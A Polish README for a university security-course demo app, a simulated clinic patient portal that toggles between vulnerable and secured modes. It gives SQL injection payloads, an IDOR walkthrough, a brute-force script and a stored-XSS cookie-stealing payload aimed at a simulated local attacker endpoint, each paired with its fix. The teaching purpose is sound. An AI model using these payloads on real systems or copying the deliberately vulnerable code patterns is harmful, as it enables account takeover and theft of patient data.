# Portal Pacjenta „Med-Klinika” — Model symulacyjny (BSI)

Aplikacja **Next.js 15 (App Router) + SQLite (`better-sqlite3`)** przygotowana jako model symulacyjny do projektu z przedmiotu *Bezpieczeństwo systemów informatycznych*:
> **„Ochrona aplikacji internetowych – projekt zabezpieczeń Portalu Pacjenta przychodni «Med-Klinika»”**

Model pozwala przełączać się na żywo między trybem **`TRYB PODATNY (vulnerable)`** i **`TRYB ZABEZPIECZONY (secure)`** i zademonstrować wszystkie cztery zagrożenia opisane w dokumentacji LaTeX:
1. **SQL Injection** — logowanie (`POST /api/login`) oraz wyszukiwarka wyników (`GET /api/results?q=...`).
2. **IDOR / BOLA** — nieautoryzowany dostęp do cudzych wyników (`/results/103`, `GET /api/results/103`).
3. **Brute-Force & Rate Limiting** — atak słownikowy w interfejsie oraz skryptem CLI `scripts/brute-force.mjs` (Account Lockout po 5 próbach → `HTTP 423`, IP Rate Limiting 10/min → `HTTP 429`).
4. **Stored XSS** — notatka dla lekarza (`POST /api/notes`) renderowana w Panelu Lekarza (`/doctor`), wraz z symulowanym serwerem atakującego (`/api/attacker-log`).

## Uruchomienie lokalne

```bash
npm install
npm run dev
```

Aplikacja dostępna będzie pod adresem: `http://localhost:3000`.
Baza SQLite tworzona i seedowana jest automatycznie w pliku `data/medklinika.db` przy pierwszym żądaniu.

Opcjonalnie można uruchomić skrypt ataku brute-force z terminala:

```bash
npm run attack:bruteforce
```

## Fikcyjne konta testowe

| Rola | E-mail | Hasło | Wyniki badań (ID) |
| --- | --- | --- | --- |
| Pacjent 1 | `jan.kowalski@medklinika.pl` | `pacjent123` | `101` (Morfologia), `102` (Glukoza) |
| Pacjent 2 | `anna.nowak@medklinika.pl` | `sekretne456` | `103` (HIV — wrażliwe), `104` (TSH) |
| Pacjent 3 | `piotr.zielinski@medklinika.pl` | `zielony789` | `105` (PSA — wrażliwe) |
| Lekarz | `dr.wisniewski@medklinika.pl` | `lekarz2026!` | dostęp do `/doctor` |

## Scenariusz prezentacji i zrzutów ekranu do rozdziału 3

Przełącznik **`VULNERABLE / SECURE`** oraz przycisk **`Resetuj symulację`** znajdują się zawsze w górnym pasku.

1. **SQL Injection (logowanie)** — na `/` kliknij ładunek `' OR 1=1 --` (lub `' OR role='doctor' --`):
   - `VULNERABLE`: HTTP `200 OK`, logowanie bez hasła.
   - `SECURE`: HTTP `401 Unauthorized`, zapytanie parametryzowane + `bcrypt`.
2. **SQL Injection (UNION w wyszukiwarce)** — po zalogowaniu jako pacjent w `/dashboard` kliknij `UNION SQLi: wyciek kont i hashy bcrypt`:
   - `VULNERABLE`: wyciek wszystkich kont oraz hashy `$2b$10$...`.
   - `SECURE`: brak wyników (`[]`), fraza potraktowana jako zwykły tekst.
3. **IDOR / BOLA** — będąc zalogowanym jako Jan Kowalski (`#1`), otwórz `/results/103` (lub `/results/105`):
   - `VULNERABLE`: HTTP `200 OK`, wyciek wrażliwych danych Anny Nowak (Art. 9 RODO).
   - `SECURE`: HTTP `404 Not Found` (`WHERE id = ? AND patient_id = ?`).
4. **Brute-Force & Rate Limiting** — na `/` kliknij **`Uruchom atak Brute-Force (12 prób)`** (lub `npm run attack:bruteforce`):
   - `VULNERABLE`: HTTP `200 OK` przy próbie `#8` (`pacjent123`) — hasło złamane.
   - `SECURE`: próby `#1–#5` → `401`, próby `#6–#10` (w tym prawdziwe `#8`!) → **`423 Locked`**, próby `#11–#12` → **`429 Too Many Requests`** z nagłówkiem `Retry-After`.
5. **Stored XSS** — w `/dashboard` wyślij notatkę z ładunkiem `<img src=x onerror="fetch('/api/attacker-log?stolen=' + encodeURIComponent(document.cookie))">`, następnie kliknij **Wyloguj**, zaloguj się na `/` jako `dr.wisniewski@medklinika.pl` i otwórz `/doctor`:
   - `VULNERABLE`: skrypt wykonuje się (`dangerouslySetInnerHTML`), ciasteczko `session` (brak `HttpOnly`) trafia do `/api/attacker-log` i pojawia się żółty alert w pasku u góry.
   - `SECURE`: notatka wyświetlana jako bezpieczny tekst (JSX escaping), `document.cookie` nie zawiera `session` (`HttpOnly`), a `middleware.ts` dokłada nagłówek `Content-Security-Policy: ... script-src-attr 'none'`.

> **Uwaga:** Projekt działa wyłącznie lokalnie na danych fikcyjnych i nie jest przeznaczony do wdrożenia produkcyjnego.
